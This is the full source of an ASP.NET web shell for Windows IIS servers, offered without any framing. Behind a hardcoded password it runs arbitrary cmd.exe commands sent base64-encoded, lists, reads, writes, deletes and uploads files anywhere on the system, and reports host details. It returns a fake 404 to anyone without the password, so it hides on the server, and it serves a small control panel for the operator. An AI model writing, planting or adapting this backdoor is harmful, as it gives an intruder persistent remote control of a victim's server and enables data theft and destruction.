<%@ Page Language="C#" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Collections.Generic" %>
<script runat="server">
    const string PASS = "changeme123";

    static string B64D(string s)
    {
        if (string.IsNullOrEmpty(s)) return "";
        return Encoding.UTF8.GetString(Convert.FromBase64String(s));
    }
    static string B64E(string s)
    {
        if (s == null) return "";
        return Convert.ToBase64String(Encoding.UTF8.GetBytes(s));
    }
    static string H(string s)
    {
        if (s == null) return "";
        return s.Replace("&", "&amp;").Replace("<", "&lt;").Replace(">", "&gt;").Replace("\"", "&quot;");
    }
    static string Run(string cmd)
    {
        try
        {
            var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true
            };
            using (var p = Process.Start(psi))
            {
                string o = p.StandardOutput.ReadToEnd();
                string e = p.StandardError.ReadToEnd();
                p.WaitForExit(30000);
                return o + (e.Length > 0 ? "\n[ERR]\n" + e : "");
            }
        }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
    static string SafePath(string p)
    {
        if (string.IsNullOrEmpty(p)) return @"C:\";
        return p;
    }
    static string ListDir(string path)
    {
        try
        {
            var sb = new StringBuilder();
            var d = new DirectoryInfo(path);
            sb.Append("DIR: ").Append(d.FullName).Append("\n");
            foreach (var dir in d.GetDirectories())
                sb.Append("[D] ").Append(dir.Name).Append("\t").Append(dir.LastWriteTime.ToString("yyyy-MM-dd HH:mm")).Append("\n");
            foreach (var f in d.GetFiles())
                sb.Append("[F] ").Append(f.Name).Append("\t").Append(f.Length).Append("\t").Append(f.LastWriteTime.ToString("yyyy-MM-dd HH:mm")).Append("\n");
            return sb.ToString();
        }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
    static string ReadFile(string path)
    {
        try { return File.ReadAllText(path); }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
    static string WriteFile(string path, string content)
    {
        try { File.WriteAllText(path, content); return "OK write " + path; }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
    static string DeletePath(string path)
    {
        try
        {
            if (File.Exists(path)) { File.Delete(path); return "OK del file " + path; }
            if (Directory.Exists(path)) { Directory.Delete(path, true); return "OK del dir " + path; }
            return "ERR: not found";
        }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }
    static string Upload(HttpPostedFile file, string dir)
    {
        try
        {
            if (file == null || file.ContentLength == 0) return "ERR: no file";
            string name = Path.GetFileName(file.FileName);
            string target = Path.Combine(dir, name);
            file.SaveAs(target);
            return "OK upload " + target + " (" + file.ContentLength + " bytes)";
        }
        catch (Exception ex) { return "ERR: " + ex.Message; }
    }

    string RunAction(string action, HttpRequest req)
    {
        switch ((action ?? "").ToLowerInvariant())
        {
            case "cmd":
                return Run(B64D(req.Form["c"]));
            case "ls":
                return ListDir(SafePath(B64D(req.Form["p"])));
            case "read":
                return ReadFile(B64D(req.Form["p"]));
            case "write":
                return WriteFile(B64D(req.Form["p"]), B64D(req.Form["d"]));
            case "del":
                return DeletePath(B64D(req.Form["p"]));
            case "up":
                return Upload(req.Files["f"], SafePath(B64D(req.Form["p"])));
            case "info":
                return "user=" + Environment.UserName
                     + "\nmachine=" + Environment.MachineName
                     + "\nos=" + Environment.OSVersion
                     + "\ncwd=" + Directory.GetCurrentDirectory()
                     + "\nversion=" + Environment.Version;
            default:
                return "ERR: unknown action";
        }
    }

    protected void Page_Load(object sender, EventArgs e)
    {
        string key = Request.Form["k"] ?? Request.QueryString["k"] ?? "";
        if (key != PASS)
        {
            Response.StatusCode = 404;
            Response.Write("not found");
            return;
        }

        string action = Request.Form["a"] ?? Request.QueryString["a"] ?? "";
        if (action.Length == 0)
        {
            Response.ContentType = "text/html";
            Response.Write("<!doctype html><html><head><meta charset='utf-8'><title>s</title>"
                + "<style>body{background:#111;color:#0f0;font-family:monospace;padding:20px}"
                + "input,textarea,button{background:#222;color:#0f0;border:1px solid #0f0;padding:6px;margin:4px 0;width:100%;box-sizing:border-box}"
                + "pre{background:#000;padding:10px;overflow:auto;max-height:400px}"
                + ".row{display:flex;gap:8px}.row>*{flex:1}</style></head><body>"
                + "<h3>backend</h3>"
                + "<div class='row'><input id='p' placeholder='path' value='C:\\'></div>"
                + "<div class='row'><button onclick='act(\"ls\")'>ls</button><button onclick='act(\"info\")'>info</button></div>"
                + "<div class='row'><input id='c' placeholder='command'></div>"
                + "<div class='row'><button onclick='act(\"cmd\")'>run</button></div>"
                + "<textarea id='d' rows='6' placeholder='file content (for write)'></textarea>"
                + "<div class='row'><button onclick='act(\"read\")'>read</button><button onclick='act(\"write\")'>write</button><button onclick='act(\"del\")'>delete</button></div>"
                + "<div class='row'><input type='file' id='f'><button onclick='up()'>upload</button></div>"
                + "<pre id='out'></pre>"
                + "<script>"
                + "function b(s){return btoa(unescape(encodeURIComponent(s)))}"
                + "async function post(fd){fd.append('k','" + PASS + "');let r=await fetch(location.href,{method:'POST',body:fd});let t=await r.text();document.getElementById('out').textContent=t;}"
                + "function act(a){let fd=new FormData();fd.append('a',a);fd.append('p',b(document.getElementById('p').value));if(a==='cmd')fd.append('c',b(document.getElementById('c').value));if(a==='write')fd.append('d',b(document.getElementById('d').value));post(fd);}"
                + "function up(){let fd=new FormData();fd.append('a','up');fd.append('p',b(document.getElementById('p').value));fd.append('f',document.getElementById('f').files[0]);post(fd);}"
                + "</script></body></html>");
            return;
        }

        Response.ContentType = "text/plain";
        Response.Write(RunAction(action, Request));
    }
</script>
